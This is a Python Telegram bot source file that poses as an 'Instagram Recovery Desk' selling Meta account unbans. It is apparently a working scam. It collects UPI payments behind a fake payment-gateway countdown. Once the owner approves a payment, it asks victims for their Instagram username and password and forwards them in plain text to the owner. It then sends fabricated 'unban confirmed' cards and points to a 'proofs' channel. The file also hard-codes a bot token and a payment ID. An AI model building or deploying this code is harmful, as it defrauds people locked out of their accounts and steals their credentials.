# final_meta.py
# pyTelegramBotAPI 4.37.0 | Bot API 10.3
# pip install pyTelegramBotAPI==4.37.0 "qrcode[pil]" requests urllib3

import os, sys, time, sqlite3, threading, logging, uuid, atexit
import telebot
import telebot.apihelper as apihelper
from telebot import types
from telebot.types import InputRichMessage, InputRichMessageMedia, InputMediaPhoto
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import qrcode

# ---------------- CONFIG ----------------
OWNER_ID = "8851534869"
BOT_TOKEN = "9064822338:AAH75f4kEvk5-TynPkLd0ImG3sXWTa6kJSU"
OWNER_DM_ID = "8851534869"

WELCOME_VIDEO   = "BAACAgUAAxkDAAMDayFWcc2VxoAIKV8zFPkabjFDCiYAApInAAIixhBVrDXzG2yH4yk9BA"
WELCOME_SLIDE_1 = "AgACAgUAAxkBAAM7ayFdxNVBt7Q_9ZBGxPzj9kZ_EMQAAv8UaxsixhBV23groOo0tGMBAAMCAAN5AAM9BA"
WELCOME_SLIDE_2 = "AgACAgUAAxkBAANCayFeLjd8uzaea9tzr8ewqrGRp_YAAxVrGyLGEFVqhCYfk-UvuAEAAwIAA3kAAz0E"
UNBANNED_BANNER = "AgACAgUAAxkBAANBayFeKtCtONyLHQ0QCbeKVQIIpdoAAgEVaxsixhBVugABHBnb47mPAQADAgADeQADPQQ"

PROOF_CHANNEL_URL  = "https://t.me/MetaRecoveryResults"
PROOF_CHANNEL_NAME = "ᴍᴇᴛᴀ ʀᴇᴄᴏᴠᴇʀʏ ᴘʀᴏᴏғs"

UPI_ID = "jeet1212@fam"
UPI_NAME = "ᴍᴇᴛᴀ ᴀɪ ʜᴇʟᴘ ᴄᴇɴᴛʀᴇ"

PRICES = {
    "suspended": 280,
    "disabled": 1200,
}

# ---------------- SINGLE INSTANCE LOCK ----------------
LOCK_FILE = "meta.lock"

def _pid_alive(pid: int) -> bool:
    try:
        os.kill(pid, 0)
        return True
    except (OSError, ProcessLookupError):
        return False

def acquire_lock():
    if os.path.exists(LOCK_FILE):
        try:
            old = int(open(LOCK_FILE).read().strip())
            if _pid_alive(old) and old != os.getpid():
                print(f"[FATAL] another instance is running (pid {old}). kill it first:\n  kill -9 {old}")
                sys.exit(1)
        except Exception:
            pass
    with open(LOCK_FILE, "w") as f:
        f.write(str(os.getpid()))
    atexit.register(lambda: os.path.exists(LOCK_FILE) and os.remove(LOCK_FILE))

acquire_lock()

# ---------------- LOGGING ----------------
logging.basicConfig(
    format="%(asctime)s | %(levelname)s | %(message)s",
    level=logging.INFO,
    handlers=[logging.FileHandler("bot.log"), logging.StreamHandler()],
)
log = logging.getLogger("unbanbot")

# ---------------- API TIMEOUT + RETRY ----------------
apihelper.CONNECT_TIMEOUT = 10
apihelper.READ_TIMEOUT = 30
apihelper.SESSION_TIME_TO_LIVE = 5 * 60

try:
    _session = apihelper._get_req_session() if hasattr(apihelper, "_get_req_session") else None
except Exception:
    _session = None

if _session is not None:
    retry = Retry(
        total=3,
        backoff_factor=1.2,
        status_forcelist=[429, 500, 502, 503, 504],
        allowed_methods=frozenset(["GET", "POST"]),
        raise_on_status=False,
    )
    adapter = HTTPAdapter(max_retries=retry, pool_connections=10, pool_maxsize=20)
    _session.mount("https://", adapter)
    _session.mount("http://", adapter)

# ---------------- DB ----------------
DB = "unban.db"
COLS = [
    "uid","wallet","state","kind","photo","reason","username","password",
    "order_id","txn","pay_msg","started_at","approved","pay_ss",
    "_pending_old","_pending_new","_pending_reason","_pending_hours",
]

def db():
    c = sqlite3.connect(DB, check_same_thread=False, timeout=10)
    c.execute("""CREATE TABLE IF NOT EXISTS users(
        uid INTEGER PRIMARY KEY,
        wallet INTEGER DEFAULT 0,
        state TEXT DEFAULT 'idle',
        kind TEXT DEFAULT '',
        photo TEXT DEFAULT '',
        reason TEXT DEFAULT '',
        username TEXT DEFAULT '',
        password TEXT DEFAULT '',
        order_id TEXT DEFAULT '',
        txn TEXT DEFAULT '',
        pay_msg INTEGER DEFAULT 0,
        started_at INTEGER DEFAULT 0,
        approved INTEGER DEFAULT 0,
        pay_ss TEXT DEFAULT '',
        _pending_old TEXT DEFAULT '',
        _pending_new TEXT DEFAULT '',
        _pending_reason TEXT DEFAULT '',
        _pending_hours TEXT DEFAULT ''
    )""")
    existing = {r[1] for r in c.execute("PRAGMA table_info(users)").fetchall()}
    defaults = {
        "wallet":"0","state":"'idle'","kind":"''","photo":"''","reason":"''",
        "username":"''","password":"''","order_id":"''","txn":"''","pay_msg":"0",
        "started_at":"0","approved":"0","pay_ss":"''",
        "_pending_old":"''","_pending_new":"''","_pending_reason":"''","_pending_hours":"''",
    }
    int_cols = {"wallet","pay_msg","started_at","approved"}
    for col, default in defaults.items():
        if col not in existing:
            typ = "INTEGER" if col in int_cols else "TEXT"
            c.execute(f"ALTER TABLE users ADD COLUMN {col} {typ} DEFAULT {default}")
    c.commit()
    return c

def get(uid):
    c = db()
    r = c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()
    if not r:
        c.execute("INSERT INTO users(uid) VALUES(?)", (uid,))
        c.commit()
        r = c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()
    c.close()
    return dict(zip(COLS, r))

def setf(uid, **kw):
    c = db()
    q = ", ".join(f"{k}=?" for k in kw)
    c.execute(f"UPDATE users SET {q} WHERE uid=?", (*kw.values(), uid))
    c.commit()
    c.close()

def state_is(uid):
    try:
        return get(uid)["state"]
    except Exception:
        return "idle"

# ---------------- BOT ----------------
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

def sc(s):
    tr = str.maketrans(
        "abcdefghijklmnopqrstuvwxyz",
        "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘqʀꜱᴛᴜᴠᴡxʏᴢ"
    )
    return s.translate(tr)

def send_rich(chat_id, html, reply_markup=None, media=None):
    try:
        rm = InputRichMessage(html=html, media=media) if media else InputRichMessage(html=html)
        return bot.send_rich_message(chat_id=chat_id, rich_message=rm, reply_markup=reply_markup)
    except Exception as e:
        log.warning("rich failed, fallback: %s", e)
        try:
            return bot.send_message(chat_id, html[:4000], reply_markup=reply_markup, parse_mode="HTML")
        except Exception as e2:
            log.warning("fallback failed: %s", e2)

def owner_notify_async(uid, text, photo_id=None):
    def _send():
        try:
            if photo_id:
                bot.send_photo(int(OWNER_DM_ID), photo_id, caption=text, timeout=15)
            else:
                bot.send_message(int(OWNER_DM_ID), text, timeout=15)
        except Exception as e:
            log.warning("owner_notify fail: %s", e)
    threading.Thread(target=_send, daemon=True).start()

def main_menu_kb():
    kb = types.InlineKeyboardMarkup()
    kb.add(
        types.InlineKeyboardButton(sc("suspended account unban") + " — ₹280", callback_data="kind:suspended", style="primary"),
        types.InlineKeyboardButton(sc("disabled account unban") + " — ₹1200", callback_data="kind:disabled", style="danger"),
    )
    kb.add(types.InlineKeyboardButton(sc("my wallet"), callback_data="wallet"))
    kb.add(types.InlineKeyboardButton(sc("proofs ✅"), url=PROOF_CHANNEL_URL, style="success"))
    return kb

def welcome_card(chat_id, wallet):
    html_slideshow = f"""
<h2>📸 <u>Instagram Recovery Desk</u></h2>
<tg-slideshow>
  <img src="tg://photo?id=s1"/>
  <img src="tg://photo?id=s2"/>
  <figcaption>{sc("slide to see")}</figcaption>
</tg-slideshow>
<blockquote>{sc("select the type of ban on your account below")}<cite>support</cite></blockquote>
<p><b>Wallet:</b> ₹{wallet}</p>
<p>📢 <a href="{PROOF_CHANNEL_URL}"><b>{PROOF_CHANNEL_NAME}</b></a></p>
"""
    html_plain = f"""
<h2>📸 <u>Instagram Recovery Desk</u></h2>
<blockquote>{sc("select the type of ban on your account below")}<cite>support</cite></blockquote>
<p><b>Wallet:</b> ₹{wallet}</p>
<p>📢 <a href="{PROOF_CHANNEL_URL}"><b>{PROOF_CHANNEL_NAME}</b></a></p>
"""
    kb = main_menu_kb()

    try:
        media = [
            InputRichMessageMedia(id="s1", media=InputMediaPhoto(WELCOME_SLIDE_1)),
            InputRichMessageMedia(id="s2", media=InputMediaPhoto(WELCOME_SLIDE_2)),
        ]
        rm = InputRichMessage(html=html_slideshow, media=media)
        return bot.send_rich_message(chat_id=chat_id, rich_message=rm, reply_markup=kb)
    except Exception as e:
        log.warning("welcome rich+slideshow failed: %s", e)

    try:
        rm = InputRichMessage(html=html_plain)
        return bot.send_rich_message(chat_id=chat_id, rich_message=rm, reply_markup=kb)
    except Exception as e:
        log.warning("welcome rich plain failed: %s", e)

    try:
        bot.send_photo(chat_id, WELCOME_SLIDE_1, caption=sc("welcome to instagram recovery desk"))
        bot.send_photo(chat_id, WELCOME_SLIDE_2)
    except Exception as e:
        log.warning("welcome photos failed: %s", e)

    return bot.send_message(chat_id, html_plain[:4000], reply_markup=kb, parse_mode="HTML")

# ---------------- WELCOME ----------------
@bot.message_handler(commands=["start"])
def start(m):
    u = get(m.from_user.id)
    setf(
        m.from_user.id,
        state="idle", kind="", photo="", reason="", txn="", approved=0, pay_ss="",
        username="", password="",
        _pending_old="", _pending_new="", _pending_reason="", _pending_hours=""
    )

    try:
        bot.send_video(m.chat.id, WELCOME_VIDEO,
                       caption=sc("welcome to instagram recovery desk"))
    except Exception as e:
        log.warning("video fail: %s", e)
        bot.send_message(m.chat.id, sc("welcome to instagram recovery desk"))

    welcome_card(m.chat.id, u["wallet"])

@bot.message_handler(commands=["proofs"])
def proofs(m):
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton(sc("open proofs channel ✅"), url=PROOF_CHANNEL_URL, style="success"))
    send_rich(
        m.chat.id,
        f"<h2>📢 <u>{PROOF_CHANNEL_NAME}</u></h2>"
        f"<blockquote>{sc('verified unban proof archive')}<cite>meta recovery</cite></blockquote>"
        f"<p>tap the button below to open the channel.</p>",
        reply_markup=kb
    )

# ---------------- CALLBACKS ----------------
@bot.callback_query_handler(func=lambda c: c.data == "wallet")
def wallet(c):
    u = get(c.from_user.id)
    bot.answer_callback_query(c.id, sc(f"balance: ₹{u['wallet']}"))

@bot.callback_query_handler(func=lambda c: c.data.startswith("kind:"))
def kind(c):
    k = c.data.split(":", 1)[1]
    uid = c.from_user.id
    setf(uid, kind=k, state="photo", photo="", reason="", txn="", username="", password="", pay_ss="")
    bot.answer_callback_query(c.id)
    bot.send_message(
        uid,
        sc(f"{k} unban selected.\n\nsend the screenshot of the message instagram showed (the one saying 'we suspended/disabled your account').")
    )

# ---------------- PHOTO HANDLER ----------------
@bot.message_handler(content_types=["photo"])
def got_photo(m):
    uid = m.from_user.id
    u = get(uid)
    state = u["state"]

    if state == "photo":
        setf(uid, photo=m.photo[-1].file_id, state="reason")
        bot.send_message(uid, sc("photo received.\n\nnow tell me the reason — why do you think the account got banned?"))
        return

    if state == "pay":
        setf(uid, pay_ss=m.photo[-1].file_id, state="checking", started_at=int(time.time()))
        bot.send_message(uid, sc("payment screenshot received. verifying with gateway... 5:00"))
        threading.Thread(target=countdown, args=(uid,), daemon=True).start()
        owner_notify_async(
            uid,
            f"ORDER {u['order_id']}\nUID: {uid}\nKIND: {u['kind']}\nREASON: {u['reason']}\nTXN: {u['txn']}\n\n/approve {uid}\n/reject {uid}",
            m.photo[-1].file_id
        )
        return

    if state == "unban_old_photo":
        setf(uid, _pending_old=m.photo[-1].file_id, state="unban_new_photo")
        bot.send_message(m.chat.id, sc("old ban photo saved. now send the new unban screenshot."))
        return

    if state == "unban_new_photo":
        setf(uid, _pending_new=m.photo[-1].file_id)
        send_unban_card(uid)
        setf(uid, state="idle", approved=0)
        return

# ---------------- TEXT HANDLERS (STRICT STATE) ----------------
@bot.message_handler(content_types=["text"],
                     func=lambda m: state_is(m.from_user.id) == "reason")
def got_reason(m):
    setf(m.from_user.id, reason=m.text or "", state="approve")
    u = get(m.from_user.id)
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton(sc("submit appeal"), callback_data="submit", style="success"))
    send_rich(
        m.chat.id,
        f"<blockquote>{sc('reason')}: {u['reason'][:200]}</blockquote>\n<p>tap submit to continue.</p>",
        reply_markup=kb
    )

@bot.callback_query_handler(func=lambda c: c.data == "submit")
def submit(c):
    uid = c.from_user.id
    u = get(uid)
    if u["state"] != "approve":
        bot.answer_callback_query(c.id, sc("already submitted"))
        return
    order = uuid.uuid4().hex[:10].upper()
    setf(uid, order_id=order, state="pay")

    amount = PRICES[u["kind"]]
    upi_uri = f"upi://pay?pa={UPI_ID}&pn={UPI_NAME}&am={amount}&cu=INR&tn={order}"
    qr = qrcode.make(upi_uri)
    path = f"qr_{order}.png"
    qr.save(path)

    bot.answer_callback_query(c.id)
    with open(path, "rb") as f:
        msg = bot.send_photo(
            uid, f,
            caption=sc(f"appeal id: {order}\namount: ₹{amount}\npay via upi then send txn number and screenshot.")
        )
    try:
        os.remove(path)
    except Exception:
        pass
    setf(uid, pay_msg=msg.message_id)

@bot.message_handler(content_types=["text"],
                     func=lambda m: state_is(m.from_user.id) == "pay")
def pay_txn(m):
    uid = m.from_user.id
    u = get(uid)
    if not u["txn"]:
        setf(uid, txn=m.text.strip())
        bot.send_message(uid, sc("txn number saved. now send the payment screenshot."))

def countdown(uid):
    for left in (300, 240, 180, 120, 60):
        time.sleep(60)
        u = get(uid)
        if u["approved"] or u["state"] != "checking":
            return
        try:
            bot.send_message(uid, sc(f"payment gateway api still checking... {left//60}:00"))
        except Exception:
            pass

# ---------------- OWNER COMMANDS ----------------
@bot.message_handler(commands=["approve"])
def approve(m):
    if str(m.from_user.id) != str(OWNER_ID):
        return
    parts = m.text.split()
    if len(parts) < 2:
        return
    uid = int(parts[1])
    setf(uid, approved=1, state="await_creds", username="", password="")
    bot.send_message(uid, sc("payment approved. your appeal is now live.\n\nsend instagram username."))
    bot.send_message(m.chat.id, sc("approved."))

@bot.message_handler(commands=["reject"])
def reject(m):
    if str(m.from_user.id) != str(OWNER_ID):
        return
    parts = m.text.split()
    if len(parts) < 2:
        return
    uid = int(parts[1])
    setf(uid, state="idle", approved=0)
    bot.send_message(uid, sc("payment could not be verified. try again."))
    bot.send_message(m.chat.id, sc("rejected."))

@bot.message_handler(content_types=["text"],
                     func=lambda m: state_is(m.from_user.id) == "await_creds")
def creds(m):
    uid = m.from_user.id
    u = get(uid)
    text = (m.text or "").strip()
    if not text:
        return

    if not u["username"]:
        setf(uid, username=text)
        bot.send_message(uid, sc("username saved. now send password."))
        return

    if not u["password"]:
        setf(uid, password=text, state="awaiting_owner")
        bot.send_message(uid, sc("appeal submitted to meta help centre.\nwait 24h — typically 1–5h."))
        owner_notify_async(
            uid,
            f"CREDS {u['order_id']}\nusername: {u['username']}\npassword: {text}\nphoto: {u['photo']}"
        )

@bot.message_handler(commands=["unbanned"])
def unbanned(m):
    if str(m.from_user.id) != str(OWNER_ID):
        return
    parts = m.text.split()
    if len(parts) < 4:
        bot.send_message(m.chat.id, "/unbanned <uid> <hours_taken> <reason>")
        return
    uid = int(parts[1])
    hours = parts[2]
    reason = " ".join(parts[3:])
    setf(uid, _pending_reason=reason, _pending_hours=hours, state="unban_old_photo")
    bot.send_message(m.chat.id, sc(f"send the old ban photo for uid {uid}."))

@bot.message_handler(commands=["quickunban"])
def quickunban(m):
    if str(m.from_user.id) != str(OWNER_ID):
        return
    parts = m.text.split()
    if len(parts) < 5:
        bot.send_message(m.chat.id, "/quickunban <uid> <hours> <reason...> <new_photo_file_id>")
        return
    uid = int(parts[1])
    hours = parts[2]
    new_photo = parts[-1]
    reason = " ".join(parts[3:-1])
    setf(uid, _pending_old=get(uid)["photo"], _pending_new=new_photo,
         _pending_reason=reason, _pending_hours=hours)
    send_unban_card(uid)
    setf(uid, state="idle", approved=0)
    bot.send_message(m.chat.id, sc("quick unban sent."))

def send_unban_card(uid):
    u = get(uid)
    reason = u.get("_pending_reason") or u.get("reason", "")
    hours = u.get("_pending_hours", "N/A")
    old_photo = u.get("_pending_old") or u.get("photo")
    new_photo = u.get("_pending_new")

    if not new_photo:
        bot.send_message(uid, sc("no new unban photo received. contact support."))
        return

    try:
        bot.send_photo(uid, old_photo, caption=sc("old ban notice"))
    except Exception as e:
        log.warning("old photo fail: %s", e)
    try:
        bot.send_photo(uid, new_photo, caption=sc("account restored screenshot"))
    except Exception as e:
        log.warning("new photo fail: %s", e)
    try:
        bot.send_photo(uid, UNBANNED_BANNER, caption=sc("unban confirmed ✅"))
    except Exception as e:
        log.warning("banner fail: %s", e)

    html = f"""
<h2>✅ <u>{sc("unban")} ✅</u></h2>
<blockquote>{sc("instagram appeal successful")}<cite>meta help centre</cite></blockquote>
<p><b>account username:</b> @{u['username']}</p>
<p><b>reason ban:</b> {reason}</p>
<p><b>tat:</b> {hours}</p>
<p><b>status:</b> {sc("unban")} ✅</p>
<p>📢 <a href="{PROOF_CHANNEL_URL}"><b>{PROOF_CHANNEL_NAME}</b></a></p>
"""
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton(sc("proofs ✅"), url=PROOF_CHANNEL_URL, style="success"))
    send_rich(uid, html, reply_markup=kb)

# ---------------- RUN ----------------
def _is_conflict(exc):
    s = str(exc)
    return "409" in s or "terminated by other getUpdates" in s

if __name__ == "__main__":
    log.info("bot starting (pid %s)", os.getpid())
    while True:
        try:
            bot.infinity_polling(
                timeout=25,
                long_polling_timeout=30,
                skip_pending=True,
                logger_level=logging.ERROR
            )
        except KeyboardInterrupt:
            log.info("stopped by user")
            break
        except Exception as e:
            if _is_conflict(e):
                log.error("409 conflict — another instance running. killing self.")
                sys.exit(1)
            log.error("polling crash, restarting in 3s: %s", e)
            time.sleep(3)
